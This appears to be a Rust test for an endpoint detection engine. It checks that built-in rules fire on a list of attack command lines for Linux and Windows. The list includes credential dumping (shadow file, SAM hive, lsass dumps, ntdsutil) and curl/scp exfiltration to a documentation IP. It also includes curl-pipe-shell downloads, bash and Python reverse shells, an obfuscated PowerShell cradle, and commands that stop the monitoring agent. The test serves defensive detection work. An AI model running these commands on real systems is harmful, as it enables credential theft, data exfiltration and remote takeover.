//! Which built-in rules fire on common credential theft, exfiltration, injection and self-defence commands.
use ilios_core::{Event, EventCategory, OsFamily, ProcessInfo};
use ilios_detect::{Engine, EngineConfig, builtin_rules};

fn run(os: OsFamily, exe: &str, cmd: &str) -> Vec<String> {
    let mut e = Engine::new(EngineConfig::default());
    assert!(e.set_rules(builtin_rules()).is_empty());
    let name = exe.rsplit(['/', '\\']).next().unwrap().to_string();
    let mut ev = Event::new("t", EventCategory::Process, "process_start").process(ProcessInfo {
        name: Some(name),
        exe: Some(exe.into()),
        cmdline: Some(cmd.into()),
        user: Some("bob".into()),
        ..Default::default()
    });
    ev.os = os;
    e.process(&ev).into_iter().map(|d| d.rule_id).collect()
}

#[test]
fn coverage() {
    use OsFamily::*;
    let cases = [
        ("cred", Linux, "/usr/bin/cat", "cat /etc/shadow"),
        ("cred", Linux, "/usr/sbin/unshadow", "unshadow /etc/passwd /etc/shadow"),
        ("cred", Linux, "/usr/bin/cp", "cp /root/.ssh/id_ed25519 /tmp/k"),
        ("cred", Linux, "/usr/bin/cat", "cat /home/bob/.aws/credentials"),
        ("cred", Linux, "/usr/bin/gcore", "gcore -o /tmp/d 812"),
        ("cred", Linux, "/usr/bin/cat", "cat /etc/ilios/server.toml /var/lib/ilios/master.key"),
        ("cred", Windows, r"C:\Windows\System32\reg.exe", r"reg save hklm\sam C:\t\s"),
        ("cred", Windows, r"C:\Windows\System32\reg.exe", r"reg save HKEY_LOCAL_MACHINE\SAM C:\t\s"),
        ("cred", Windows, r"C:\Windows\System32\rundll32.exe", r"rundll32.exe comsvcs.dll, MiniDump 612 C:\t\l.dmp full"),
        ("cred", Windows, r"C:\Windows\System32\rundll32.exe", r"rundll32.exe comsvcs.dll, #+000024 612 C:\t\l.dmp full"),
        ("cred", Windows, r"C:\t\procdump64.exe", r"procdump64.exe -accepteula -ma lsass.exe l.dmp"),
        ("cred", Windows, r"C:\t\pd.exe", r"pd.exe -accepteula -mm 612 l.dmp"),
        ("cred", Windows, r"C:\Windows\System32\ntdsutil.exe", r#"ntdsutil "ac i ntds" "ifm" "create full c:\t" q q"#),
        ("exfil", Linux, "/usr/bin/curl", "curl -T /tmp/db.sql https://203.0.113.9/u"),
        ("exfil", Linux, "/usr/bin/curl", "curl -F file=@/etc/passwd https://203.0.113.9/u"),
        ("exfil", Linux, "/usr/bin/scp", "scp -r /srv/data x@203.0.113.9:"),
        ("exfil", Linux, "/usr/bin/rclone", "rclone copy /srv/data remote:x"),
        ("inject", Linux, "/usr/bin/sh", "sh -c curl -s http://203.0.113.9/x | sh"),
        ("inject", Linux, "/usr/bin/sh", "sh -c curl -s http://203.0.113.9/x -o /home/bob/x; sh /home/bob/x"),
        ("inject", Linux, "/usr/bin/bash", "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"),
        (
            "inject",
            Linux,
            "/usr/bin/python3",
            "python3 -c import os,pty,socket;s=socket.socket();s.connect((\"203.0.113.9\",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"sh\")",
        ),
        ("inject", Linux, "/usr/bin/gdb", "gdb -p 812 -batch -ex call (int)system(\"id\")"),
        ("inject", Linux, "/usr/bin/env", "env LD_PRELOAD=/home/bob/x.so /usr/sbin/sshd"),
        (
            "inject",
            Windows,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
        ),
        (
            "inject",
            Windows,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell $a='down'+'loadstring';(new-object net.webclient).$a('http://x')|&('i'+'ex')",
        ),
        ("inject", Windows, r"C:\Windows\System32\rundll32.exe", r"rundll32.exe C:\Users\bob\AppData\Local\Temp\x.dll,Run"),
        ("inject", Windows, r"C:\Windows\System32\regsvr32.exe", "regsvr32 /s /n /u /i:http://203.0.113.9/x.sct scrobj.dll"),
        ("self", Linux, "/usr/bin/kill", "kill -9 812"),
        ("self", Linux, "/usr/bin/systemctl", "systemctl --now disable ilios-agent"),
        ("self", Linux, "/usr/bin/systemctl", "systemctl stop ilios-agent"),
        ("self", Windows, r"C:\Windows\System32\net.exe", "net stop ilios-agent"),
    ];
    // Not visible in the command line alone: a bare pid says nothing about the target (the rule
    // agent-stopped-not-restarted covers the result), and split strings need script block logging.
    let known_gaps = ["kill -9 812", "powershell $a="];
    let missed: Vec<_> = cases
        .iter()
        .filter(|(_, os, exe, cmd)| run(*os, exe, cmd).is_empty() && !known_gaps.iter().any(|g| cmd.starts_with(g)))
        .map(|(kind, _, _, cmd)| format!("{kind}: {cmd}"))
        .collect();
    assert!(missed.is_empty(), "no rule fires on:\n{}", missed.join("\n"));
}
